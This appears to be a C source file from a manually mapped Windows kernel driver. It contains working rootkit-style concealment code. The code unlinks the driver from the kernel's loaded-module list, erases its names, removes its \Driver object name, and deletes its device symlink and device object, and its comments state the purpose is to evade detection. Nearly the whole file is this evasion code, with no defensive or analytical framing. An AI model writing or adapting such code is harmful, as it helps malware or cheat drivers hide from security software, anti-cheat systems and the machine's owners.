// cloak.c — C11, Windows x64: unlink the driver's KLDR entry and drop the device symlink after attach.
#include "drv.h"

static VOID McEraseDriverName(PUNICODE_STRING string)
{
    if (string->Buffer && string->Length)
        RtlZeroMemory(string->Buffer, string->Length);
    string->Length = 0;
    string->MaximumLength = 0;
}

NTSTATUS McCloak(VOID)
{
    if (g_Mc.Cloaked)
        return STATUS_SUCCESS;

    PDRIVER_OBJECT driver = g_Mc.DriverObject;
    if (driver)
    {
        // IoCreateDriver names the object in \Driver even when no image loader
        // entry backs it, so DriverSection is NULL on every manual map. The
        // directory entry is the detection: a driver object with no module and
        // no DeviceCount history. Drop the name unconditionally and keep the
        // reference the namespace held.
        ObReferenceObjectByPointer(driver, 0, NULL, KernelMode);
        ObMakeTemporaryObject(driver);
    }
    if (driver && driver->DriverSection)
    {
        PUCHAR kldr = (PUCHAR)driver->DriverSection;
        PLIST_ENTRY links = (PLIST_ENTRY)(kldr + 0x00);
        if (links->Flink && links->Blink && links->Flink != links && links->Blink != links)
        {
            RemoveEntryList(links);
            links->Flink = links;
            links->Blink = links;
        }

        McEraseDriverName((PUNICODE_STRING)(kldr + MC_LDR_FULL_NAME));
        McEraseDriverName((PUNICODE_STRING)(kldr + MC_LDR_BASE_NAME));
        // Keep DllBase and SizeOfImage: the kernel uses them when the driver unloads.
    }

    if (driver && driver->DriverName.Buffer && driver->DriverName.Length)
        McEraseDriverName(&driver->DriverName);

    McWriteStatus(L"Cloaked", 1);
    g_Mc.Cloaked = TRUE;
    return STATUS_SUCCESS;
}

VOID McHideDevice(VOID)
{
    // The client cannot see this happen. The registry is the only witness:
    // Hidden=1 says the name left the namespace, and when.
    McWriteStatus(L"Hidden", 1);

    if (g_Mc.SymlinkCreated)
    {
        UNICODE_STRING symlink;
        RtlInitUnicodeString(&symlink, MC_SYMLINK_NAME);
        IoDeleteSymbolicLink(&symlink);
        g_Mc.SymlinkCreated = FALSE;
    }

    if (g_Mc.DeviceObject)
    {
        // The client's open handle keeps the object alive; the name leaves the namespace now.
        IoDeleteDevice(g_Mc.DeviceObject);
        g_Mc.DeviceObject = NULL;
    }
}
